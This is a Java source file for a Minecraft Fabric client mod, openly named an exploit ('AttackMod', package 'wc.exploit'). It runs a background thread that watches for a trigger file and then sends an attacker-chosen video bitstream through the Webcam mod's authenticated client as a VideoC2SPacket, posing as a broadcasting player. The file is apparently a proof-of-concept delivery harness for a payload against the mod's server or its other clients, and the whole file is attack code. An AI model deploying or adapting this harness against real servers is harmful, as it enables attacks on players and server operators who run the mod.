package wc.exploit;

import net.fabricmc.api.ClientModInitializer;
import ru.dimaskama.webcam.client.net.WebcamClient;
import ru.dimaskama.webcam.net.NalUnit;
import ru.dimaskama.webcam.net.packet.VideoC2SPacket;

import java.io.File;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;

/**
 * Tiny attacker helper: when the trigger file exists (its content is the path of
 * the Annex-B bitstream to send) and the mod's WebcamClient is authenticated,
 * send one VideoC2SPacket carrying that bitstream, exactly as a broadcasting
 * player would.
 */
public class AttackMod implements ClientModInitializer {
    private static final String TRIGGER = "attack.trigger";

    @Override
    public void onInitializeClient() {
        Thread t = new Thread(AttackMod::watch, "wc-exploit");
        t.setDaemon(true);
        t.start();
        System.out.println("[WC-EXPLOIT] watcher thread started");
    }

    private static void watch() {
        while (true) {
            try {
                Thread.sleep(250);
                File flag = new File(TRIGGER);
                if (!flag.isFile()) continue;
                String p = new String(Files.readAllBytes(flag.toPath()), StandardCharsets.UTF_8).trim();
                flag.delete();
                if (p.isEmpty()) continue;
                WebcamClient c = WebcamClient.getInstance();
                if (c == null || !c.isAuthenticated()) {
                    System.out.println("[WC-EXPLOIT] not authenticated yet, will retry: " + p);
                    Files.write(flag.toPath(), p.getBytes(StandardCharsets.UTF_8));
                    continue;
                }
                byte[] payload = Files.readAllBytes(Path.of(p));
                System.out.println("[WC-EXPLOIT] authenticated as " + c.getPlayerUuid() + ", sending payload " + payload.length + " bytes via " + c.getServerAddress());
                c.send(new VideoC2SPacket(new NalUnit(1, payload)));
                System.out.println("[WC-EXPLOIT] VideoC2SPacket sent");
            } catch (Throwable e) {
                e.printStackTrace();
            }
        }
    }
}
